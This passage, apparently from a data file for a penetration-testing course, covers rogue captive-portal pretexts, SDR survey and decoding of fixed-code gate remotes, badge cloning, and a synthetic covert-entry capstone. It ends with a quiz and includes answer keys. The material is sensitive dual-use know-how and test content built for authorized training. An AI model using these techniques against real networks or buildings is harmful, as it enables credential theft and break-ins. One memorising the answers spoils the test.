            text: "Read the three location blocks against the cheat sheet. Two probes are redirected into the pretext, which is what the operator wants — the device sees a hijacked probe, concludes it is captive, and throws the login view at the user with the pretext page inside it. One location returns a genuine success response verbatim: those devices mark the network healthy, browse nowhere, and never see the portal unless they type an address themselves. Every portal deployment gets this review before the window opens — one honest response and a whole platform goes dark.",
          },
          {
            type: "callout",
            tone: "opsec",
            title: "A rogue AP is an interception device",
            text: "The authorization names the SSIDs, the window, the transmission power and the retention rule for anything the portal collects. The pretext page carries the client's own branding only with written permission, and the portal never asks for more than the ruleset allows — one password field too many is a reportable incident against yourself, and the report documents every credential captured and purged.",
          },
          {
            type: "list",
            items: [
              "Deploy the twin where the signal wins — clients follow reachability, not loyalty",
              "Answer probes for in-scope networks only; karma on an open radio is how engagements end early",
              "Redirect every connectivity probe into the pretext — one genuine success response silences a whole platform",
              "Match the portal's look to the client's real login page only inside the signed rules",
              "Log what the portal collects with timestamps, and purge per the retention rule after the report",
            ],
          },
        ],
        task: {
          prompt: `One of the platform probes in this lesson's theory is answered with its genuine success response. Which platform's clients will therefore conclude they have working internet and never auto-open the pretext page? Reply with the platform name, lower case.`,
          format: "The platform name, one word, lower case.",
          example: "e.g. android",
        },
        answer: {
          type: "input",
          accepted: ["windows"],
          explain:
            "The desktop platform's probe asks for a specific text body and the deployed configuration returns exactly that, status and string, so the connectivity indicator marks the network healthy and the login view never auto-opens for those devices. The phone platforms are redirected into the pretext, which forces the captive view onto their screens. The fix is to redirect that probe too — a portal that satisfies any detection check has silenced itself for a whole fleet.",
        },
        hints: [
          "Match each location block against the table of what every platform's probe treats as a pass.",
          "Two probes are redirected to the pretext page; one location returns the response a passing check expects.",
          "The platform whose genuine success body is served verbatim concludes it has internet and never surfaces the portal.",
        ],
        guidewalk: [
          "Read each platform's probe expectation from the detection table.",
          "Compare it with the response the configuration actually returns for that probe path.",
          "The platform whose expectation is genuinely satisfied never opens the login view.",
        ],
        xp: 130,
        minutes: 30,
      },
      {
        id: "WRL-205-L3",
        idx: 3,
        title: "From RF to Door: SDR Reconnaissance, Badge Radio and the Entry Chain",
        brief: "Read the site's radio budget with an SDR, decode fixed-code remotes, and connect RF findings to the physical entry chain.",
        theory: [
          {
            type: "p",
            text: "Past the Wi-Fi band, a facility's radio budget is a map of its perimeter: gate openers, door controllers, sensors and badge systems all transmit, and most of them were installed to be convenient, not to be quiet. Software-defined radio turns that budget into readable text — and unlike the wireless attacks of the earlier lessons, the receive side is almost always legal, which makes RF reconnaissance the safest intelligence you will ever collect on a site. The discipline is the same as every recon discipline: observe, decode, classify, and only then decide.",
          },
          {
            type: "p",
            text: "A receiver survey starts wide and narrows: sweep the bands of interest, log what transmits and when, and only then aim a decoder at the interesting carriers. The cheap dongles cover the ISM bands comfortably for receive; transmission-capable hardware stays in the bag unless the authorization explicitly covers it. Two bands carry most of a logistics site's periphery — 433.92 MHz for remotes and sensors, and the 868 MHz European band for meters and telemetry. Below all of them, at 125 kHz, the badge layer runs on inductive coupling: different physics, the same reconnaissance habit.",
          },
          {
            type: "table",
            head: ["Band", "Typical emitters at a logistics site", "What reconnaissance yields"],
            rows: [
              ["433 MHz ISM", "gate and shutter remotes, motion and tire-pressure sensors", "fixed or rolling codes, timing and duty cycles"],
              ["868 MHz SRD", "smart meters, LoRa telemetry, some alarm links", "traffic patterns and a device inventory"],
              ["125 kHz LF", "prox cards on doors and turnstiles", "badge format and identifier reads at close range"],
              ["2.4 GHz", "the corporate and visitor networks, and everything between", "the wireless attack surface of the earlier lessons"],
            ],
          },
          {
            type: "p",
            text: "The decisive classification is whether a remote's code is fixed or rolling. A fixed code transmits the same frame on every press — capture one clean transmission and the door answers you for as long as the opener's battery lasts. Rolling-code systems derive each frame from the last; a replay lands nowhere unless you also block the genuine press or hijack the sequence, and the modern implementations resist both. The reconnaissance answer is the same either way: capture, decode, classify — before any thought of transmission.",
          },
          {
            type: "code",
            lang: "bash",
            caption: "The SDR workflow, survey to decode",
            code: `# survey the gate's band first: what transmits, and when
rtl_power -f 433M:434M:1k -i 10 -g 40 gate-band.csv

# unknown pulsed carrier: save raw and analyze, never guess
rtl_433 -f 433.92M -a -S unknown

# known device families decode on the spot
rtl_433 -f 433.92M

# the badge layer, read with the client's own issued badge
# (Proxmark3, in contact with the card):
proxmark3> lf hid read`,
          },
          {
            type: "p",
            text: "The badge layer feeds the entry plan, and the entry plan is a chain, not a door. A read of the site's own card yields its format and identifier — enough to know what a clone would carry, and with a writable card, enough to build one for the demonstration. The physical chain then does what radio cannot: tailgating walks a confident operator through a credentialed user's wake, piggybacking is the same walk with consent, and the lock itself — pin tumbler, wafer, mortise, or the crash bar on the fire route — decides what a bypass tool or an alarm contact will and will not tolerate. Cameras close the loop, and the recurring finding is an approach path beautifully covered while the door line itself sits out of frame.",
          },
          {
            type: "code",
            lang: "text",
            caption: "Task data — the gate remote at dock one, captured during the window",
            code: `Artifact — the gate remote at dock one, captured during the
authorized window with the pulse analyzer (433.92 MHz, AM/OOK).
The remote is a PT2262-family fixed-code unit: each bit is one
carrier burst, a long burst encodes a one, a short burst
encodes a zero, most significant bit first. The frame's final
eight bursts, in transmission order (task data):

  burst   carrier high   gap after
  1       0.34 ms        1.03 ms
  2       1.02 ms        0.35 ms
  3       1.01 ms        0.34 ms
  4       0.35 ms        1.02 ms
  5       0.33 ms        1.04 ms
  6       1.03 ms        0.34 ms
  7       0.34 ms        1.02 ms
  8       1.02 ms        0.35 ms`,
          },
          {
            type: "callout",
            tone: "opsec",
            title: "The receive-only rule is your license to be curious",
            text: "Listening on the ISM bands and reading badge formats is reconnaissance; transmitting a replay, cloning a card you were not issued, or touching a lock is a separate authorization question with its own line on the ruleset. Every captured signal is logged with time, frequency and location — the report's RF section is evidence, not anecdotes.",
          },
          {
            type: "list",
            items: [
              "Survey wide, decode narrow: band sweeps first, demodulation only where the energy lives",
              "Classify every emitter as fixed-code or rolling-code before considering any transmission",
              "Badge reads happen with an issued card, in contact, logged frame by frame",
              "Physical entries are chains: the door, the lock, the camera line and the human path are one system",
              "The recurring camera finding is the covered approach with the door line out of frame",
            ],
          },
        ],
        task: {
          prompt: `Decode the final byte of the gate remote's frame from the analyzer capture in this lesson's theory, applying the encoding the capture describes. Reply with the byte in hexadecimal, zero-x prefixed.`,
          format: "The byte in hexadecimal, zero-x prefixed.",
          example: "e.g. 0x3f",
        },
        answer: {
          type: "input",
          accepted: ["0x65", "65"],
          explain:
            "The eight bursts classify as short, long, long, short, short, long, short, long — zero one one zero zero one zero one. Grouped most significant bit first, that is the nibbles zero-one-one-zero and zero-one-zero-one: six and five, so the frame ends with the byte whose hexadecimal value is zero-x-six-five. It is a fixed-code remote, so this frame is the replay target the physical phase inherits.",
        },
        hints: [
          "Classify each burst by the width of its carrier-on period, not by the gap that follows it.",
          "Long bursts are ones and short bursts are zeros; write the bit string in transmission order.",
          "Group the eight bits into two nibbles, most significant first, and combine them into one hexadecimal byte.",
        ],
        guidewalk: [
          "Sort each burst into the long or short class using the captured carrier widths.",
          "Assemble the bit sequence in transmission order, most significant bit first.",
          "Convert the two nibbles into a single hexadecimal byte value.",
        ],
        xp: 130,
        minutes: 35,
      },
      {
        id: "WRL-205-L4",
        idx: 4,
        title: "Capstone: Wireless-to-Physical at Nordhafen Logistics",
        brief: "Correlate the wireless harvest, RF recon and camera coverage into one defensible covert-entry count.",
        theory: [
          {
            type: "p",
            text: "The capstone runs the whole course against one synthetic target: the Nordhafen Logistics riverside depot. The scope pairs a wireless posture assessment with a physical entry demonstration, and the deliverable is a single number the client's security team can act on — how many doors a competent attacker could open quietly, using only what the air and the yard gave away. Three artifact groups carry the engagement: the phase results from the rogue-authenticator and RF work, the depot's access-control matrix, and the camera coverage plan from the walkthrough.",
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact 1 — phase results from the authorized windows (task data)",
            code: `Artifact 1 — phase results, from the authorized windows
(task data):

wireless (rogue authenticator, in-scope SSIDs only):
  NORDHAFEN-CORP   three inner-method credential sets harvested
                   (network access only; the door controllers
                   ride a separate wired segment)

radio (receive-only, ISM band):
  roll-up gate A, dock 1   fixed-code remote, family A — full
                           frame captured; the vendor's demo
                           board confirmed the family operates
                           this gate
  roll-up gate B, dock 2   same vendor, family B carrier — no
                           clean frame captured during the window

badge layer (issued staff card, read with consent):
  format and identifier recovered; a writable card carries the
  clone for the demonstration — the badge belongs to the dock
  staff group`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact 2 — the depot's access-control matrix (task data)",
            code: `Artifact 2 — the depot's access-control matrix, exported
from the badge system with the client's operator (task data):

  door                         operated by
  D1  reception turnstile      office badge group
  D2  office corridor door     office badge group
  D3  roll-up gate A, dock 1   fixed-code remote, family A
  D4  roll-up gate B, dock 2   fixed-code remote, family B
  D5  fire exit, north wall    crash bar, no exterior release
  D6  dock man-door            dock badge group`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact 3 — camera coverage from the walkthrough (task data)",
            code: `Artifact 3 — camera coverage, from the walkthrough and the
CCTV plan the client shared (task data):

  camera   frames
  C1       reception turnstile and the office corridor door
  C2       the fire exit on the north wall
  C3       the vehicle yard approach — no door in frame`,
          },
          {
            type: "p",
            text: "The count chains the artifacts in a fixed order. First operability: a door counts only if something captured during the phases operates it — the cloned badge's group and the captured radio family are the keys the engagement actually holds. Then observability: a door leaves the count if any camera frames it, however well the approach path is watched. The intersection is the covert-entry set, and the report walks it door by door, citing the artifact line that put each door in or kept it out. Nothing here touches the depot — the count is derived entirely from collected data, and the demonstration entry the client approves happens later, on camera, with their escort.",
          },
          {
            type: "callout",
            tone: "opsec",
            title: "The demonstration is theater with rules",
            text: "One door, one method, the client's escort present, the entry timed and relocked: the number in the report is the finding, and the demonstration exists only to make the client believe the number. A covert entry attempted for real — unescorted and undocumented — is not a finding; it is a liability, and it ends engagements.",
          },
          {
            type: "list",
            items: [
              "Operability first: what captured material actually operates each door",
              "Observability second: any camera framing a door removes it from the covert set",
              "Doors with no exterior release are not entry points, however unobserved they sit",
              "A radio family captured for one gate does not operate its sibling — the matrix decides, not the vendor",
              "Every door in the count is cited to the artifact line that qualifies or disqualifies it",
            ],
          },
        ],
        task: {
          prompt: `Cross the three artifacts in this lesson's theory. How many of the depot's doors are both operable with the material captured during the engagement phases and outside every camera's field of view?`,
          format: "A single integer.",
          example: "e.g. 4 if four doors qualified",
        },
        answer: {
          type: "input",
          accepted: ["2"],
          explain:
            "The cloned badge belongs to the dock group, which operates the dock man-door, and the captured radio family operates roll-up gate A. The camera plan frames the reception and corridor doors and the fire exit, while the yard camera frames no door at all — so both the gate and the man-door sit unobserved. The second roll-up gate runs a family never captured, the office doors need a badge group the clone does not hold, and the fire exit has no exterior release: two doors survive both tests.",
        },
        hints: [
          "Start from the access matrix: which doors do the cloned badge's group and the captured radio family actually operate?",
          "Then strike every door that any camera frames, using the coverage table — one camera watches no door at all.",
          "Intersect the operable set with the unobserved set; remember the second roll-up gate runs a different code family.",
        ],
        guidewalk: [
          "List the doors the captured material can operate — the cloned badge's group and the captured radio family.",
          "Remove from that list every door any camera frames.",
          "Count the doors that survive both tests.",
        ],
        xp: 150,
        minutes: 40,
      },
    ],
    assessment: {
      title: "WRL-205 Certification Check",
      questions: [
        {
          q: "What single supplicant-side setting decides whether a rogue access point can harvest enterprise credentials?",
          options: [
            "The outer tunnel's cipher suite selection",
            "The access point's channel width during association",
            "Whether validation of the server certificate is enforced with a pinned authority — without it the rogue terminates the tunnel itself",
            "The pairwise key rotation interval after reassociation",
          ],
        },
        {
          q: "Why are certificate-based EAP methods largely immune to rogue-authenticator credential harvesting?",
          options: [
            "The supplicant authenticates with a device key pair and there is no password-equivalent secret to capture",
            "The method refuses the gigahertz bands used by portable rogues",
            "The authentication server rejects anonymous outer identities outright",
            "The access point buffers the exchange until a second factor arrives",
          ],
        },
        {
          q: "A depot gate opener is driven by a fixed-code remote in the ISM band. What is the operative risk to report?",
          options: [
            "The opener's motor can be stalled by duty-cycle limits",
            "A captured transmission can be replayed later — nothing about the code changes between presses",
            "The remote's battery can be drained from a distance",
            "The fixed code rotates with the vehicle ignition",
          ],
        },
        {
          q: "Which control most reliably stops an unauthorized person from walking in behind a credentialed employee?",
          options: [
            "A reminder-signage campaign at the door",
            "A wider entry lane that slows pedestrian flow",
            "A camera positioned on the approach path",
            "An anti-tailgating interlock such as an optical turnstile or mantrap admitting one credential at a time",
          ],
        },
        {
          q: "During site reconnaissance a consultant hears an unknown pulsed carrier near the loading gate. What is the correct next move before anything is transmitted?",
          options: [
            "Replay a matching code at once to test the door's response",
            "Transmit a stronger carrier to force a fail-safe open state",
            "Capture and characterize the modulation and timing first — observation precedes any transmission",
            "Log it as telemetry noise and move to the next door",
          ],
        },
      ],
      answers: [
        { idx: 2, why: "Pinned validation is the only thing stopping the rogue from terminating the outer tunnel; without it the inner exchange belongs to the attacker." },
        { idx: 0, why: "Certificate supplicants hold a private key and prove identity mathematically — no password-equivalent secret exists for a rogue to read." },
        { idx: 1, why: "Fixed codes repeat verbatim on every press, so one clean capture is a permanent key to the door until the hardware is replaced." },
        { idx: 3, why: "Interlocks enforce single-person entry mechanically; signage and cameras observe tailgating but do not prevent it." },
        { idx: 2, why: "Observation precedes transmission: characterize the signal and confirm scope first, because transmitting is the step that needs authorization." },
      ],
      passScore: 4,
      xp: 150,
    },
  },
];
